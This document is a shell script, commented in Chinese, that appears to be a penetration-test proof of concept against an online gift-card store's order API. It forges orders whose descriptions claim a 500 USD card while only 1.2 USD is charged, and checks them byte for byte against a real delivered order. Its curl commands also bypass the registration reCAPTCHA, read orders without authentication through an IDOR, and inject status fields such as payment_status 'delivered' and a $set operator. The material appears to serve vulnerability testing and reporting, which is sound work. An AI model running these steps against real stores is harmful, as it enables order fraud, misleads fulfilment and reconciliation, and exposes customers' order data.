# ============================================================================
# 下单接口「描述跟客户端走、定价跟 productId 走」解耦验证
# 形态：POST /api/orders/{gateway} 接收 cartItems[]，服务端只按 productId 查库定价，
#       却把客户端提供的 brandName / productValue 原样拼进 order_description
#       （格式固定为 "{qty}x of {brandName} {productValue} \n"）
# 结论：能用最低价 SKU 造出与真实高价已交付订单「逐字节相同」的订单描述
#       ⇒ 履约/对账数据完整性缺陷；不等于免费拿卡（金额仍按 productId 收）
# ============================================================================

B=https://<TARGET_HOST>
CK='__Secure-next-auth.session-token=<SESSION_TOKEN>'   # 见「前置」
LOW='<LOW_PRICE_PRODUCT_ID>'      # 真实在售最低价商品，价 e.g. 1.2 USD
HIGH='<HIGH_PRICE_PRODUCT_ID>'    # 真实高价商品，价 e.g. 530.4 USD
REAL_ORD='<REAL_DELIVERED_ORDER_ID>'  # 任一真实已交付订单号（用于逐字节比对基准）

# ---------------------------------------------------------------------------
# 前置：一个普通会话（role=user 即可，emailVerified=false 不影响下单）
#   注册接口只校验 recaptchaToken 字段存在，传任意串即可；然后走 NextAuth credentials 登录拿 Cookie
#   若目标已修：注册回 400 recaptcha / 登录回 401，说明入口变了，先找新注册面
# ---------------------------------------------------------------------------
curl -sS "$B/api/auth/session" -H "Cookie: $CK"
#   期望 200 {"user":{"email":"...","role":"user","emailVerified":false}}

# ---------------------------------------------------------------------------
# 0) 基线：确认网关与会话有效（用低价 productId、客户端描述与库内一致）
# ---------------------------------------------------------------------------
cat > base.json <<'JSON'
{"cartItems":[{"productId":"<LOW_PRICE_PRODUCT_ID>","brandName":"<REAL_BRAND>","productValue":"<REAL_VALUE_TEXT>","productQuantity":1,"productType":"fixed","amount":null}],"email":"<YOUR_ACCOUNT_EMAIL>","affiliateCode":null,"referrer":null,"region":"WW","promoCode":null,"storeCreditUsd":0,"acceptedTerms":true,"termsVersion":"v1"}
JSON
curl -sS -X POST "$B/api/orders/nowpayments" -H "Cookie: $CK" \
  -H 'Content-Type: application/json' --data-binary @base.json
#   期望 200 {"message":"order created successfully","data":{"payment_link":"...","invoice_id":"...","order_id":"<8位HEX>"}}

# ---------------------------------------------------------------------------
# 1) 阳性：低价 productId + 高价品牌文案 ⇒ 描述被写成高价面额
#    注意 brandName 里可自带空格（服务端不做归一化，"Razer Gold" + "Razer Gold Global 500 USD"
#    会拼出双空格，这正是与真实单逐字节一致的来源）
# ---------------------------------------------------------------------------
cat > forge.json <<'JSON'
{"cartItems":[{"productId":"<LOW_PRICE_PRODUCT_ID>","brandName":"<HIGH_TIER_BRAND>","productValue":"<HIGH_TIER_BRAND> Global 500 USD","productQuantity":1,"productType":"fixed","amount":null}],"email":"<YOUR_ACCOUNT_EMAIL>","affiliateCode":null,"referrer":null,"region":"WW","promoCode":null,"storeCreditUsd":0,"acceptedTerms":true,"termsVersion":"v1"}
JSON
curl -sS -X POST "$B/api/orders/nowpayments" -H "Cookie: $CK" \
  -H 'Content-Type: application/json' --data-binary @forge.json
#   → 200 ... "order_id":"<FORGED_ORDER_ID>"

# 1b) 回读（该接口零 Cookie 即可读，本身是另一条 IDOR，见 kb#848）
curl -sS "$B/api/orders/<FORGED_ORDER_ID>"
#   期望 order_description = "1x of <HIGH_TIER_BRAND>  Global 500 USD \n"
#        payment_amount_usd  = 1.2   ← 描述 500 USD，实付 1.2 USD

# 1c) 与真实已交付订单逐字节比对（判据核心：描述层面不可区分）
curl -sS "$B/api/orders/$REAL_ORD" -o real.json
curl -sS "$B/api/orders/<FORGED_ORDER_ID>" -o forged.json
python3 - <<'PY'
import json
f=json.load(open('forged.json'))['order_description']
r=json.load(open('real.json'))['order_description']
print(repr(f)); print(repr(r))
print('IDENTICAL' if f==r else 'DIFF')
PY
#   IDENTICAL 且 payment_amount_usd 1.2 vs 510 ⇒ 定价/描述解耦成立
#   差异点：真实已交付单多出 analytics.items[0].item_variant（履约阶段服务端按 productId 写入），
#          伪造单没有该字段 —— 这是唯一能在数据层区分二者的痕迹

# ---------------------------------------------------------------------------
# 2) 阴性对照 A：金额不可篡改（证明漏洞面仅在描述字段）
#    cartItems[].amount 完全不参与计价
# ---------------------------------------------------------------------------
# 分别把 amount 设为 0.01 / 0 / -1.2 建单，回读：
#   payment_amount_usd 与 subtotalAmount 恒等于该 productId 的库定价
# 另测价格查询接口 POST /api/products/prices 传 amount=0.01/1：
#   回 price_usd / total_price_usd 仍为库内真值 ⇒ 价格只认 productId
# 反向对照：用高价 productId 配 productValue="1 Diamond" 建单 ⇒
#   order_description="1x of undefined 1 Diamond"（brandName 缺失时字面写 undefined）
#   而 payment_amount_usd 仍为高价 ⇒ 彻底解耦

# ---------------------------------------------------------------------------
# 3) 阴性对照 B：状态不可篡改（六种变体全部被服务端忽略）
# ---------------------------------------------------------------------------
# 在建单 body 顶层或 cartItems 内分别注入，各建一单后回读：
#   payment_status:"delivered" / paymentStatus:"paid" / status:"completed"
#   isPaid:true / delivered:true / {"$set":{"payment_status":"delivered","payment_amount_usd":0}}
#   回读全部仍是 "payment_status":"pending"、"payment_amount_usd":<库定价>
# 若某一变体回读变 delivered/paid ⇒ 升级为支付校验绕过（那才是真获卡通道），立即上报，勿沿用本条 medium

# ---------------------------------------------------------------------------
# 4) 判据自检（避免把数据完整性问题误报成免费拿卡）
# ---------------------------------------------------------------------------
#   · 未取得低于真实单价的可支付订单（invoice 金额仍按 productId 计算）
#   · 未把订单置为 paid/completed（三处状态注入全无效）
#   · 支付完成页 /thank-you?order_id= 不回显卡号或兑换码
#   ⇒ 结论只能记为「订单履约/对账数据完整性缺陷」，不是「零元下单」

# ---------------------------------------------------------------------------
# 常见失败原因
# ---------------------------------------------------------------------------
#   401/403 → 会话失效（NextAuth cookie 名带 __Secure- 前缀，必须 https 且 Cookie 头大小写精确）
#   500/400 → cartItems 缺 productType / acceptedTerms / termsVersion 必填项
#   描述被重算成库内真名 → 目标已修（服务端改为按 productId 取 brandName），本条失效
#   看到 amount 生效 → 与历史行为不一致，说明计价逻辑改版，需重做基线